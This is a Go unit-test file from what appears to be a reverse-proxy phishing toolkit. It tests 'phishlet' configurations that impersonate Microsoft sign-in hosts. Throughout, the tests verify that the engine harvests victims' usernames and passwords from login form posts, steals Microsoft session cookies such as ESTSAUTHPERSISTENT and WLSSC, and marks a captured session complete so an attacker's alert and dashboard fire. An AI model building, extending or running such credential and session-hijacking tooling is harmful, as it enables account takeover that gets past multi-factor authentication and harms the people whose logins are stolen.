package proxy

import (
	"context"
	"net/http"
	"net/http/httptest"
	"net/url"
	"strings"
	"testing"
	"time"
)

func mustURL(t *testing.T, raw string) *url.URL {
	t.Helper()
	u, err := url.Parse(raw)
	if err != nil {
		t.Fatalf("parse url %q: %v", raw, err)
	}
	return u
}

func mustRequest(t *testing.T, method, raw, body string) *http.Request {
	t.Helper()
	var r *http.Request
	if body == "" {
		r = httptest.NewRequest(method, raw, nil)
	} else {
		r = httptest.NewRequest(method, raw, strings.NewReader(body))
	}
	return r
}

// newCaptureEngine builds an engine from an inline phishlet body.
func newCaptureEngine(t *testing.T, body string) (*Engine, *DataStore) {
	t.Helper()
	cm := NewConfigManager()
	if err := cm.loadFromBytes([]byte(body)); err != nil {
		t.Fatalf("load phishlet: %v", err)
	}
	store := NewDataStore("", nil)
	e, err := NewEngine(cm, store, NewLureStore(""))
	if err != nil {
		t.Fatalf("engine: %v", err)
	}
	return e, store
}

const baseHosts = `"proxy_hosts":[{"phish_sub":"login","orig_sub":"login","domain":"microsoftonline.com","is_landing":true}]`

func TestCaptureCookieStoresAndCompletes(t *testing.T) {
	e, store := newCaptureEngine(t, `{"name":"t","phish_domain":"t.local",`+baseHosts+`,
		"capture":{"cookies":[{"trigger":{"hostname":"login.microsoftonline.com","path":"*"},
		"cookie":{"name":"ESTSAUTHPERSISTENT","match_value":"*"},"options":{"required":true}}]}}`)

	store.UpsertCredential("v1", "a@b.test", "", nil, "1.2.3.4", "ua", "/", "t")
	res := &http.Response{
		Request: &http.Request{URL: mustURL(t, "/x"), Host: "login.microsoftonline.com"},
		Header:  http.Header{},
	}
	res.Header.Add("Set-Cookie", "ESTSAUTHPERSISTENT=TOK; Path=/; Domain=login.microsoftonline.com")

	e.captureCookies(res, "v1", "login.microsoftonline.com", "t")

	v := store.victimByID("v1")
	if len(v.Tokens) != 1 || v.Tokens[0].Name != "ESTSAUTHPERSISTENT" {
		t.Fatalf("cookie not stored: %+v", v.Tokens)
	}
	if !store.alertedKeys["v1#0"] {
		t.Fatal("session should have been marked complete")
	}
}

func TestCaptureCookieValueMismatchSkips(t *testing.T) {
	e, store := newCaptureEngine(t, `{"name":"t","phish_domain":"t.local",`+baseHosts+`,
		"capture":{"cookies":[{"trigger":{"hostname":"login.microsoftonline.com","path":"*"},
		"cookie":{"name":"WLSSC","match_value":"~^GOOD"},"options":{"required":true}}]}}`)

	store.UpsertCredential("v1", "a@b.test", "", nil, "1.2.3.4", "ua", "/", "t")
	res := &http.Response{
		Request: &http.Request{URL: mustURL(t, "/x"), Host: "login.microsoftonline.com"},
		Header:  http.Header{},
	}
	res.Header.Add("Set-Cookie", "WLSSC=BAD; Path=/")
	e.captureCookies(res, "v1", "login.microsoftonline.com", "t")

	if v := store.victimByID("v1"); len(v.Tokens) != 0 {
		t.Fatalf("mismatched value should not store: %+v", v.Tokens)
	}
	if store.alertedKeys["v1#0"] {
		t.Fatal("mismatched value should not complete")
	}
}

func TestCaptureCookieHostTriggerScopes(t *testing.T) {
	e, store := newCaptureEngine(t, `{"name":"t","phish_domain":"t.local",`+baseHosts+`,
		"capture":{"cookies":[{"trigger":{"hostname":"login.live.com","path":"*"},
		"cookie":{"name":"WLSSC","match_value":"*"},"options":{"required":true}}]}}`)

	store.UpsertCredential("v1", "a@b.test", "", nil, "1.2.3.4", "ua", "/", "t")
	res := &http.Response{
		Request: &http.Request{URL: mustURL(t, "/x"), Host: "login.microsoftonline.com"},
		Header:  http.Header{},
	}
	res.Header.Add("Set-Cookie", "WLSSC=TOK; Path=/")
	e.captureCookies(res, "v1", "login.microsoftonline.com", "t")

	if v := store.victimByID("v1"); len(v.Tokens) != 0 {
		t.Fatal("wrong host should not store")
	}
}

func TestCompleteWhenAllRequiresEveryRule(t *testing.T) {
	e, store := newCaptureEngine(t, `{"name":"t","phish_domain":"t.local",`+baseHosts+`,
		"capture":{"complete_when":"all","cookies":[
		{"trigger":{"hostname":"login.microsoftonline.com","path":"*"},
		 "cookie":{"name":"ESTSAUTHPERSISTENT","match_value":"*"},"options":{"required":true}},
		{"trigger":{"hostname":"login.microsoftonline.com","path":"*"},
		 "cookie":{"name":"ESTSAUTH","match_value":"*"},"options":{"required":true}}]}}`)

	store.UpsertCredential("v1", "a@b.test", "", nil, "1.2.3.4", "ua", "/", "t")
	res := &http.Response{
		Request: &http.Request{URL: mustURL(t, "/x"), Host: "login.microsoftonline.com"},
		Header:  http.Header{},
	}

	res.Header.Add("Set-Cookie", "ESTSAUTHPERSISTENT=TOK; Path=/")
	e.captureCookies(res, "v1", "login.microsoftonline.com", "t")
	if store.alertedKeys["v1#0"] {
		t.Fatal("one of two required rules should not complete")
	}

	res.Header.Set("Set-Cookie", "ESTSAUTH=TOK2; Path=/")
	e.captureCookies(res, "v1", "login.microsoftonline.com", "t")
	if !store.alertedKeys["v1#0"] {
		t.Fatal("all required rules fired, should complete")
	}
}

func TestCaptureTokenReservedNames(t *testing.T) {
	e, store := newCaptureEngine(t, `{"name":"t","phish_domain":"t.local",`+baseHosts+`,
		"capture":{"tokens":{"requests":[
		{"trigger":{"hostname":"login.microsoftonline.com","path":"*","method":"POST"},
		 "locator":{"scope":"body","format":"form","match_key":"loginfmt"},"token":{"name":"#username"}},
		{"trigger":{"hostname":"login.microsoftonline.com","path":"*","method":"POST"},
		 "locator":{"scope":"body","format":"form","match_key":"passwd"},"token":{"name":"#password"}},
		{"trigger":{"hostname":"login.microsoftonline.com","path":"*","method":"POST"},
		 "locator":{"scope":"body","format":"form","match_key":"flowToken"},"token":{"name":"flowToken"}}]}}}`)

	r := mustRequest(t, "POST", "https://login.t.local/common/login",
		"loginfmt=zed%40x.test&passwd=s3cret&flowToken=FT1")
	body := readBody(r)

	e.captureTokens(r, body, "v1", "t")

	v := store.victimByID("v1")
	if v == nil {
		t.Fatal("victim not created")
	}
	if v.Username != "zed@x.test" {
		t.Fatalf("username: got %q", v.Username)
	}
	if v.Password != "s3cret" {
		t.Fatalf("password: got %q", v.Password)
	}
	if v.Custom["flowToken"] != "FT1" {
		t.Fatalf("custom token: got %q", v.Custom["flowToken"])
	}
}

func TestCaptureTokenTriggerMethodScopes(t *testing.T) {
	e, store := newCaptureEngine(t, `{"name":"t","phish_domain":"t.local",`+baseHosts+`,
		"capture":{"tokens":{"requests":[
		{"trigger":{"hostname":"login.microsoftonline.com","path":"*","method":"POST"},
		 "locator":{"scope":"body","format":"form","match_key":"passwd"},"token":{"name":"#password"}}]}}}`)

	r := mustRequest(t, "GET", "https://login.t.local/common/login", "passwd=s3cret")
	body := readBody(r)
	e.captureTokens(r, body, "v1", "t")

	if v := store.victimByID("v1"); v != nil && v.Password != "" {
		t.Fatalf("GET should not match a POST trigger, got %q", v.Password)
	}
}

// The dashboard's "Captured Sessions" only lists a sign-in that actually
// completed: username typed but no completion cookie seen is still in progress,
// and must not show up as captured (nor does the alert fire for it).
func TestGetVictimsNeedsCompletion(t *testing.T) {
	ds := NewDataStore("", nil)
	ds.UpsertCredential("v1", "a@b.test", "pw", nil, "1.2.3.4", "ua", "/", "t")
	if got := ds.GetVictims(); len(got) != 0 {
		t.Fatalf("incomplete sign-in listed as captured: %+v", got)
	}
	ds.UpsertSession("v1", "login.microsoftonline.com", "ESTSAUTHPERSISTENT", "TOK", "1.2.3.4", "t", time.Time{})
	ds.MarkComplete(ds.victimByID("v1"))
	got := ds.GetVictims()
	if len(got) != 1 || !got[0].Complete || got[0].Username != "a@b.test" {
		t.Fatalf("completed capture not listed: %+v", got)
	}
}

// A completion cookie that is not in the phishlet's auth_tokens list must
// still be recorded and mark the capture complete. Microsoft's personal
// sign-in sets WLSSC on login.live.com; if auth_tokens omits it the capture
// would otherwise sit forever as "incomplete" and never alert.
func TestCompletionCookieOutsideAuthTokens(t *testing.T) {
	e, store := newCaptureEngine(t, `{"name":"t","phish_domain":"t.local",`+baseHosts+`}`)
	store.UpsertSession("v1", "login.live.com", "fpc", "x", "1.2.3.4", "t", time.Time{})
	store.UpsertCredential("v1", "a@b.test", "pw", nil, "1.2.3.4", "ua", "/", "t")

	req := &http.Request{URL: mustURL(t, "/ppsecure/post.srf"), Host: "login.live.com"}
	req = req.WithContext(context.WithValue(req.Context(), victimCtxKey, "v1"))
	res := &http.Response{
		Request: req,
		Header:  http.Header{},
	}
	res.Header.Add("Set-Cookie", "WLSSC=TOK; Path=/; Domain=login.live.com")

	if err := e.modifyResponse(res); err != nil {
		t.Fatalf("modifyResponse: %v", err)
	}
	v := store.victimByID("v1")
	if v == nil || !v.Complete {
		t.Fatalf("capture not marked complete by a completion cookie outside auth_tokens: %+v", v)
	}
	found := false
	for _, tok := range v.Tokens {
		if tok.Name == "WLSSC" {
			found = true
		}
	}
	if !found {
		t.Fatalf("completion cookie not stored: %v", v.Tokens)
	}
}
